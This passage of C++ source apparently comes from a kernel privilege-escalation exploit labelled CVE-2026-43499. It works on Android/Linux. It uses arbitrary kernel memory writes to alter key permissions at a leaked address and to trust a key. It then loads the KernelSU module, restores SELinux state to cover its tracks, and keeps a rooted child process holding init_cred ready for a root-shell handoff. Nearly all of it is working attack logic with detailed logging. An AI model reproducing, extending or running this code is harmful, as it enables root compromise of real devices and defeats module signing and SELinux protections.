                    const ssize_t hn = read_w5_file(kHvalPath, hbuf, sizeof(hbuf));
                    if (hn > 0 && parse_bpfread_hval(hbuf, &h_addr) &&
                        attack::in_direct_map(h_addr)) {
                        h_ok = true;
                        break;
                    }
                    usleep(50000);
                }
            }
            char herrbuf[256] = {};
            (void) read_w5_file(kHvalErrPath, herrbuf, sizeof(herrbuf));
            pr_info("[W5] sent B=%zd errno=%d h_ok=%d H=0x%016zx wait_ms=%.0f hval=[%s] hval_err=[%s]\n",
                    bsent, bse, h_ok ? 1 : 0, h_addr, attack::timer_ms() - h_t0, hbuf, herrbuf);
            support::log_sync();
            if (bsent != 1) {
                pr_warning("[W5] could not send B to rooted child; skipping bpfread/W5 key install\n");
            } else if (!h_ok) {
                pr_warning("[W5] bpfread produced no valid direct-map H; skipping W5/keyadd/insmod\n");
            }

            /* 1b) Q -> rooted child snapshots the builtin_trusted_keys line from
             * /proc/keys while the original permission still has KEY_USR_VIEW. W5
             * will clear/randomise the owner byte, so K must pass the serial explicitly. */
            bool serial_ok = false;
            unsigned long long key_serial = 0;
            char keysbuf[512] = {};
            ssize_t qsent = -1;
            int qse = 0;
            const double q_t0 = attack::timer_ms();
            if (h_ok) {
                errno = 0;
                if (w5pipes.cmd_write.valid()) qsent = write(w5pipes.cmd_write.get(), "Q", 1);
                qse = errno;
                if (qsent == 1) {
                    for (int i = 0; i < 100; i++) {
                        const ssize_t qn = read_w5_file(kKeysBeforePath, keysbuf, sizeof(keysbuf));
                        if (qn > 0 && strstr(keysbuf, "builtin_trusted_keys") != nullptr) {
                            errno = 0;
                            char *qend = nullptr;
                            const unsigned long long v = strtoull(keysbuf, &qend, 16);
                            const size_t toklen = (qend != nullptr && qend > keysbuf)
                                                      ? static_cast<size_t>(qend - keysbuf)
                                                      : 0;
                            bool hex8 = toklen == 8;
                            for (size_t h = 0; h < toklen && hex8; h++) {
                                const char ch = keysbuf[h];
                                const bool ishex = (ch >= '0' && ch <= '9') ||
                                                   (ch >= 'a' && ch <= 'f') ||
                                                   (ch >= 'A' && ch <= 'F');
                                if (!ishex) hex8 = false;
                            }
                            if (errno == 0 && hex8 && v != 0) {
                                key_serial = v;
                                serial_ok = true;
                                pr_info("[W5] serial validated token_len=%zu value=0x%08llx line=[%s]\n",
                                        toklen, key_serial, keysbuf);
                                break;
                            }
                        }
                        usleep(50000);
                    }
                }
                pr_info("[W5] sent Q=%zd errno=%d serial_ok=%d serial=0x%llx wait_ms=%.0f keys_before=[%s]\n",
                        qsent, qse, serial_ok ? 1 : 0, key_serial, attack::timer_ms() - q_t0, keysbuf);
                support::log_sync();
                if (!serial_ok)
                    pr_warning("[W5] builtin_trusted_keys serial not found before W5; skipping W5/keyadd/insmod (W4 cleanup still runs)\n");
            }

            /* 1c) Parent writes the validated serial to .serial for the K runner. */
            bool serial_file_ok = false;
            if (serial_ok) {
                char serialbuf[40] = {};
                const int sbn = snprintf(serialbuf, sizeof(serialbuf), "0x%08llx\n", key_serial);
                errno = 0;
                const int sfd = open(kSerialPath, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
                const int sfe = errno;
                ssize_t swn = -1;
                int swe = 0;
                if (sfd >= 0) {
                    errno = 0;
                    swn = write(sfd, serialbuf, static_cast<size_t>(sbn > 0 ? sbn : 0));
                    swe = errno;
                    close(sfd);
                }
                serial_file_ok = (sbn > 0 && swn == sbn);
                pr_info("[W5] wrote %s value=0x%08llx bytes=%zd expected=%d open_errno=%d write_errno=%d ok=%d\n",
                        kSerialPath, key_serial, swn, sbn, sfe, swe, serial_file_ok ? 1 : 0);
                support::log_sync();
                if (!serial_file_ok) {
                    serial_ok = false;
                    pr_warning("[W5] could not persist .serial; skipping W5/keyadd/insmod (W4 cleanup still runs)\n");
                }
            }

            /* 2) W5 dynamic key-permission value write at H+0x90 */
            bool w5_route_ok = false;
            if (h_ok && serial_ok) {
                attack::slab_drain();
                attack::timer_mark("pre-W5 key perm (Zero leaf=0 value write, require right bit18)");
                memory::WriteRequest w5req = memory::WriteRequest::make(
                    h_addr + 0x90, memory::WriteMode::Zero, false);
                w5req.require_usr_write = true;
                pr_info("[W5] request target=0x%016zx mode=%d leaf=0 preserve_child=%d require_usr_write=%d\n",
                        w5req.target, static_cast<int>(w5req.mode),
                        w5req.preserve_child ? 1 : 0, w5req.require_usr_write ? 1 : 0);
                support::log_sync();
                const Status w5r = Cve2026_43499Policy::template attack_write<M>(
                    session, w5req, "W5: key perm");
                const uintptr_t w5_right = session.heap.current.fake_right;
                const unsigned w5_owner = static_cast<unsigned>((w5_right >> 16) & 0xffu);
                const unsigned w5_poss = static_cast<unsigned>((w5_right >> 24) & 0xffu);
                const unsigned w5_bit18 = static_cast<unsigned>((w5_right >> 18) & 1u);
                const unsigned w5_search = static_cast<unsigned>(((w5_owner | w5_poss) >> 3) & 1u);
                w5_route_ok = w5r != 0;
                pr_info("[W5] W5 result=%d target=0x%016zx right=0x%016zx owner=0x%02x poss=0x%02x bit18=%u search=%u\n",
                        static_cast<int>(w5r), w5req.target, w5_right, w5_owner, w5_poss, w5_bit18, w5_search);
                support::log_sync();
                if (!w5_route_ok)
                    pr_warning("[W5] W5 route failed; skipping keyadd/insmod\n");
            }

            /* 3) K -> rooted child forks keyadd+insmod runner -> .ksu_ready */
            int ksu_marker = -1;
            ssize_t ksent = -1;
            int kse = 0;
            if (w5_route_ok) {
                errno = 0;
                if (w5pipes.cmd_write.valid()) ksent = write(w5pipes.cmd_write.get(), "K", 1);
                kse = errno;
                const double k_t0 = attack::timer_ms();
                if (ksent == 1) {
                    for (int i = 0; i < 600; i++) {
                        char kbuf[32] = {};
                        const ssize_t kn = read_w5_file(kKsuReadyPath, kbuf, sizeof(kbuf));
                        if (kn > 0) {
                            if (strchr(kbuf, '1') != nullptr) ksu_marker = 1;
                            else if (strchr(kbuf, '0') != nullptr) ksu_marker = 0;
                            break;
                        }
                        usleep(50000);
                    }
                }
                pr_info("[W5] sent K=%zd errno=%d ksu_marker=%d wait_ms=%.0f\n",
                        ksent, kse, ksu_marker, attack::timer_ms() - k_t0);
            }
            char kabuf[4096] = {};
            char inbuf[2048] = {};
            const ssize_t kan = read_w5_file(kKeyaddLogPath, kabuf, sizeof(kabuf));
            const ssize_t inn = read_w5_file(kInsmodLogPath, inbuf, sizeof(inbuf));
            const bool modules_ok = proc_modules_contains("kernelsu");
            const bool install_ok = w5_route_ok && ksu_marker == 1 && modules_ok;
            pr_info("[W5] keyadd_log n=%zd [%s]\n", kan, kabuf);
            pr_info("[W5] insmod_log n=%zd [%s]\n", inn, inbuf);
            pr_info("[W5] install_ok=%d w5_route_ok=%d ksu_marker=%d modules_has_kernelsu=%d\n",
                    install_ok ? 1 : 0, w5_route_ok ? 1 : 0, ksu_marker, modules_ok ? 1 : 0);
            support::log_sync();

            /* 3b) D: last step before W4. All marker/log/module reads and prints are
             * done; ask the rooted child to write drop_caches via openat(inherited
             * /proc/sys/vm dirfd) so window-poisoned inodes are dropped, then wait
             * for its uid-pipe ack. Parent goes straight to W4 on ack: no path
             * lookups and no exec between D and W4. */
            bool drop_ok = false;
            ssize_t dsent = -1;
            int dse = 0;
            int dpoll = -1;
            ssize_t dackn = -1;
            uint32_t dack = 0;
            const double d_t0 = attack::timer_ms();
            errno = 0;
            if (w5pipes.cmd_write.valid()) dsent = write(w5pipes.cmd_write.get(), "D", 1);
            dse = errno;
            if (dsent == 1 && w5pipes.uid_read.valid()) {
                const double d_deadline = attack::timer_ms() + 5000.0;
                while (attack::timer_ms() < d_deadline) {
                    struct pollfd pf{};
                    pf.fd = w5pipes.uid_read.get();
                    pf.events = POLLIN;
                    errno = 0;
                    dpoll = poll(&pf, 1, 300);
                    if (dpoll > 0 && (pf.revents & POLLIN) != 0) {
                        errno = 0;
                        dackn = read(w5pipes.uid_read.get(), &dack, sizeof(dack));
                        break;
                    }
                    if (dpoll < 0 && errno != EINTR) break;
                }
            }
            drop_ok = (dackn == static_cast<ssize_t>(sizeof(dack)) && dack == 0x44524f50u);
            pr_info("[W5] sent D=%zd errno=%d poll=%d ack_read=%zd ack=0x%08x drop_ok=%d wait_ms=%.0f (before W4)\n",
                    dsent, dse, dpoll, dackn, dack, drop_ok ? 1 : 0, attack::timer_ms() - d_t0);
            support::log_sync();

            /* 4) W4: restore selinux_state.initialized (unchanged Zero leaf=0 value write) */
            const uintptr_t w4_pre = session.addresses.data_alias(lsprivilege::profile::selinux_enforcing());
            const uintptr_t w4_shift = session.addresses.direct_map_shift;
            attack::timer_mark("pre-W4 SELinux restore (Zero leaf=0 value write)");
            support::log_sync();
            const Status w4_ok = retry_write_stage<M>(
                session, "W4: SELinux restore", w4_pre, 1 /* Zero */, 1,
                g_exploit_session.profile.w1_settle_us(),
                verify_selinux_restored_stage, nullptr, 0 /* leaf=0 -> preserve_child value write */, false);
            const uintptr_t w4_right = session.heap.current.fake_right;
            const unsigned w4_byte2 = static_cast<unsigned>((w4_right >> 16) & 0xffu);
            const double w4_ms = attack::timer_ms();
            const int32_t w4_attr = attack::selinux_4_14_state_restored();
            pr_info("W4: result=%d state(landed)=0x%016zx shift=0x%016zx right=0x%016zx byte2=0x%02x bits[16:23]=0x%02x odd=%d since_W1=%.1fs attr_restored=%d\n",
                    static_cast<int>(w4_ok), w4_pre, w4_shift, w4_right, w4_byte2,
                    w4_byte2, static_cast<int>(w4_byte2 & 1u),
                    g_w1_done_ms >= 0.0 ? (w4_ms - g_w1_done_ms) / 1000.0 : -1.0, w4_attr);
            pr_info("[W4] selinux_restored_verify=%d\n", w4_attr);
            support::log_sync();

            /* Park the original rooted child unconditionally after the W4 attempt: it
             * keeps init_cred alive, detaches from the cmd pipe, and never sees EOF/G
             * so no root script is ever launched. */
            errno = 0;
            ssize_t psent = -1;
            if (w5pipes.cmd_write.valid()) psent = write(w5pipes.cmd_write.get(), "P", 1);
            const int pse = errno;
            pr_info("[W5] sent P park=%zd errno=%d after W4 result=%d (no G, no root script)\n",
                    psent, pse, static_cast<int>(w4_ok));
            if (psent == 1) w5pipes.cmd_write.reset();
            support::log_sync();

            if (install_ok && w4_ok && drop_ok) {
                attack::timer_mark("W5 complete: KernelSU loaded, SELinux restored");
                pr_success("[W5] KernelSU module loaded and SELinux restored; parked child, skipping frontend handoff\n");
                support::log_sync();
                run_parent_auto_activate();
                return StageResult::Done;
            }
            pr_warning("[W5] keyring/install stage failed (install_ok=%d w4_ok=%d drop_ok=%d); not running frontend handoff\n",
                       install_ok ? 1 : 0, w4_ok ? 1 : 0, drop_ok ? 1 : 0);
            support::log_sync();
            return StageResult::Failed;
        }
        /* [W3-STOP] Operator gate: stop after the W1b/W2/W3 stage chain and
         * before the frontend handoff (ksud late-load) so each stage result can
         * be inspected first. */
        constexpr bool kStopBeforeFrontendHandoff = false;
        if (kStopBeforeFrontendHandoff) {
            if (chain.ever_rooted && chain.seccomp_ok) {
                pr_success("[W3-STOP] W1b/W2/W3 stage chain finished (ever_rooted=%d seccomp_ok=%d child_alive=%d); stopping before frontend handoff (ksud late-load)\n",
                           chain.ever_rooted, chain.seccomp_ok, chain.child_alive);
            } else {
                pr_warning("[W3-STOP] stage chain incomplete (ever_rooted=%d seccomp_ok=%d child_alive=%d); stopping before frontend handoff (ksud late-load)\n",
                           chain.ever_rooted, chain.seccomp_ok, chain.child_alive);
            }
            /* The victim auto-starts the root-shell handoff when its cmd pipe
             * hits EOF while rooted, so merely returning Done here still let it
             * exec the root script as soon as this process exited.  Park the
             * rooted child explicitly ('P' -> pause forever) so the stop is
             * real: no handoff, no ksud late-load. */
            if (chain.ever_rooted && chain.child_alive) {
                victim::VictimContext &parked_pipes = session.victim;
                if (parked_pipes.cmd_write.valid()) {
                    errno = 0;
                    const ssize_t psent = write(parked_pipes.cmd_write.get(), "P", 1);
                    pr_info("[W3-STOP] rooted child parked pid=%d sent=%zd errno=%d\n",
                            static_cast<int>(parked_pipes.child()), psent, errno);
                    parked_pipes.cmd_write.reset();
                }
            }
            support::log_sync();
            return StageResult::Done;
        }
        /* The frontend handoff step finishes the run. */
        return StageResult::Continue;
    }

    /* Explicit instantiations: the catalogued middleware policies. Callers only
     * include the header; the definitions stay in this unit. */
    template StageResult Cve2026_43499Policy::run<route::SelectPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::TcpPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::MulticastPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);

    template Status Cve2026_43499Policy::attack_write<route::SelectPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::TcpPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::MulticastPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
} // namespace lsprivilege::session::backend
